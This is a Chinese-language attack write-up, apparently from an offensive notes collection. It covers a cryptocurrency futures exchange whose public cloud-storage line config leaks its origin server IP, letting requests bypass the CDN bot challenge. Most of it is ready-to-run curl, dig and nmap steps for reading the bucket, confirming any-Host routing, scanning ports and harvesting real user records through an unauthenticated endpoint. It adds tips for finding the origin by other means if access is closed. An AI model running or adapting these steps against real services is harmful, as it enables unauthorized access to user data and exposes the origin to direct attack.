# 阿里云 OSS 线路配置桶匿名可读 → 生产源站 IP 直连绕过 CDN 边缘人机校验

## 一、结论

某白标合约交易所的生产线路配置文件放在阿里云 OSS 加速桶里，`line/` 目录下的备份对象匿名可读：

| 对象 | 结果 |
|---|---|
| `line/line-url-bak` | 200 / 209B，1 条线路 |
| `line/line-url-1` | 200 / 730B，4 条线路 |

下发内容形如：

```json
{"code":0,"msg":"success","data":[{"en":"line-c-1-1",
  "lineUrl":"https://<IP-用横杠>.sslip.io",
  "otcUrl":"https://<IP-用横杠>.sslip.io/otc"}]}
```

`sslip.io` 会把该域名直接解析成同一个 IP。该 IP：

- 443 对公网开放，TLS 证书 `CN=<IP-用横杠>.sslip.io`（Let's Encrypt）；
- **不做 vhost 校验**，任意 Host 头（主域 / 备用域 / 随便一个域名 / localhost）都路由到同一生产后端；
- 返回的业务 JSON 与 CDN 背后的生产后端同源（同一条 `reminder/settings/user/1` 记录可交叉比对）；
- 80 端口是 certbot 用的 `SimpleHTTP/0.6 Python/3.x`，只列 `.well-known/acme-challenge/`，说明这台就是给该线路域名签证书的那台机器。

## 二、为什么是「绕过」

主站经 CDN 访问时，部分路径（如 `/uc/p/app/version`）返回的不是业务数据，而是 278B 的 `fl_js_validator_269` 挑战页：

```html
<script>document.cookie='...';window.location.reload()</script>
```

同一条路径打到源站 IP 上：

```
HTTP/1.1 200
{"code":-1,"msg":"请选择平台","data":null}
```

即边缘层的人机校验 / 反爬节流只存在于 CDN 那一跳，源站本身没有。效果：

1. 免挑战直取业务接口（含本族已知的未授权 IDOR 面），可高速枚举；
2. 源站 IP 暴露给直接攻击与 DDoS，CDN 的防护价值被清零；
3. 源站证书里就带着 IP，等于把「这台是生产机」写在了证书上。

## 三、前置条件

- 能上公网；配置桶对象匿名可读（无需任何凭据 / Cookie / token / sign）；
- 本机无「按 Host 分流」的 HTTP 代理干扰（必须 `--noproxy '*'`，否则会看到全 200 的假象）。

## 四、复现步骤

### 1) 匿名读线路配置

```bash
BUCKET=<bucket-name>
curl -s -m 10 "https://$BUCKET.oss-accelerate.aliyuncs.com/line/line-url-bak"
curl -s -m 10 "https://$BUCKET.oss-accelerate.aliyuncs.com/line/line-url-1"
```

判据：200，JSON 里带 `lineUrl` / `otcUrl`。

### 2) 解析源站 IP + 证书定性

```bash
LINEHOST=<ip-用横杠>.sslip.io
dig +short "$LINEHOST"
curl -k --noproxy '*' -sv "https://$LINEHOST/" 2>&1 | grep -E 'subject|issuer'
```

### 3) 确认「任意 Host 都到同一后端」

```bash
ORIGIN=<源站IP>
for h in <主域> <备用域> ae261001app.cfd localhost; do
  curl -s -k --noproxy '*' -H "Host: $h" \
    -o /dev/null -w "$h %{http_code} %{size_download}\n" \
    "https://$ORIGIN/futures/fapi/market/v1/public/time"
done
```

期望每次都 `200 47`，body：

```json
{"code":0,"msg":"success","data":1793576058168}
```

### 4) 核心证据：挑战页 vs 业务响应

```bash
# 经 CDN
curl -s "https://<主域>/uc/p/app/version"
# → 200 / 278B  fl_js_validator_269 挑战页

# 直连源站
curl -s -k --noproxy '*' -H "Host: <主域>" "https://$ORIGIN/uc/p/app/version"
# → 200 / 47B  {"code":-1,"msg":"请选择平台","data":null}
```

两侧同路径、同 Host，一边是挑战、一边是业务 JSON = 绕过成立。

### 5) 用直连面收割已知未授权接口

```bash
curl -s -k --noproxy '*' -H "Host: <主域>" \
  "https://$ORIGIN/futures/fapi/market/v1/public/event/reminder/settings/user/1"
# → 200 / 256B 真实用户提醒记录（与主站同库）
```

### 6) 端口与服务指纹

```bash
curl -s -k --noproxy '*' "http://$ORIGIN/" | head
# → Server: SimpleHTTP/0.6 Python/3.12.3，仅列 .well-known/acme-challenge/
nmap -Pn -p 22,80,443,8080,8443,9090,3306,6379,9200 "$ORIGIN"
# → 80/443 open，其余 closed
```

## 五、判据与常见失败原因

| 现象 | 含义 |
|---|---|
| 桶对象 403 `AccessDenied` | ACL 已收紧；改从前端 bundle 的 apiBase、CT 日志、CNAME 链继续找源站 |
| sslip.io 解析出的 IP 与配置不符 | 线路已换机，先 `dig` 再打 |
| 经本地代理测任意 Host 全 200 | 代理按 Host 分流造成的假象，必须 `--noproxy '*'` 或无代理 VPS 复核 |
| 根路径 548B nginx 404 / 直连超时 | 该 Host 不在这台后端上 / 源站做了源 IP ACL；不是绕过失败，换 Host 或换出口 |
| 只有 public 前缀通、`/uc/u/*` 仍 403 | 源站只代理了 public 面，属于数据面扩大而非账号面失守 |

## 六、同族条目关系（避免重复投入）

- `aeget-clone-fronts-no-fljs-unauth-reminder-idor`：**备用前端域名**绕过 fl_js，机制是第三者反代；本条是**源站 IP 直连**，机制是配置桶泄露 + 无 vhost 校验，两条独立成立、可互为备份入口。
- `aeget-futures-reminder-settings-idor-unauth`：拿到入口后要打的数据面。
- `aeget-futures-springdoc-apidocs-actuator-health-unauth`：同一前缀下的接口清单来源。
- `proxy-host-header-false-origin`：做 Host 头命中判定前必读的代理陷阱。
